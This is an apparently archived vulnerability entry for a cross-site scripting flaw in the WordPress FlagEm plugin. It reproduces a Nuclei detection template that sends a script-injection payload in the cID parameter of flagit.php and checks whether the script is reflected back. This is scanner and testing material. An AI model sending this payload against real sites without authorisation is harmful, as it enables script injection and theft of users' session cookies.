---
title: 'wp-flagem-xss: WordPress FlagEm - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress FlagEm
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-flagem-xss.yaml
biupoc_url: https://poc.biu.life/ti/EXTLkzih_ivXW30PLcM5x5ilrwHw8dA4Ixr1AgfEN9GUM0CY5BYZRft-CS6BGLIa8rnm7chlIZCuK9L1R4wP00v-iKrjqeUH-rKchqk
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-flagem-xss.yaml
- https://wpscan.com/vulnerability/3833da45-cf4c-46fb-923e-1ffd733ea38d/
- https://github.com/ping-0day/templates/blob/main/wp-flagem-xss.yaml
- https://s4e.io/tools/wordpress-flagem-cross-site-scripting
- https://wpscan.com/plugin/FlagEm/
- https://rstforums.com/forum/topic/67961-wordpress-flagem-cross-site-scripting/
---

# wp-flagem-xss: WordPress FlagEm - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/EXTLkzih_ivXW30PLcM5x5ilrwHw8dA4Ixr1AgfEN9GUM0CY5BYZRft-CS6BGLIa8rnm7chlIZCuK9L1R4wP00v-iKrjqeUH-rKchqk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress FlagEm
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress FlagEm plugin contains a cross-site scripting vulnerability. An attacker can execute arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.

## PoC

```yaml
id: wp-flagem-xss

info:
  name: WordPress FlagEm - Cross-Site Scripting
  author: daffainfo
  severity: high
  description: WordPress FlagEm plugin contains a cross-site scripting vulnerability. An attacker can execute arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.
  reference:
    - https://www.exploit-db.com/exploits/38674
    - https://vulners.com/packetstorm/PACKETSTORM:122505
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-79
  metadata:
    max-request: 2
  tags: wordpress,xss,wp-plugin,edb,vuln

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: word
        internal: true
        words:
          - '/wp-content/plugins/FlagEm/'

  - method: GET
    path:
      - '{{BaseURL}}/wp-content/plugins/FlagEm/flagit.php?cID=%22%3E%3C%2Fscript%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E'

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "</script><script>alert(document.domain)</script>"
        part: body

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100ca04bd9dc6cd4de9807890e9bb2b20092c14f6eb61b3b000b93445cd87d67039022100abba828c3923094424932428cebdddae2379dec600829994532940335d3d924a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-flagem-xss-wordpress-flagem-cross-site-scripting.yaml`](../../pocs/2025/2025_wp-flagem-xss-wordpress-flagem-cross-site-scripting.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-flagem-xss.yaml
- https://wpscan.com/vulnerability/3833da45-cf4c-46fb-923e-1ffd733ea38d/
- https://github.com/ping-0day/templates/blob/main/wp-flagem-xss.yaml
- https://s4e.io/tools/wordpress-flagem-cross-site-scripting
- https://wpscan.com/plugin/FlagEm/
- https://rstforums.com/forum/topic/67961-wordpress-flagem-cross-site-scripting/
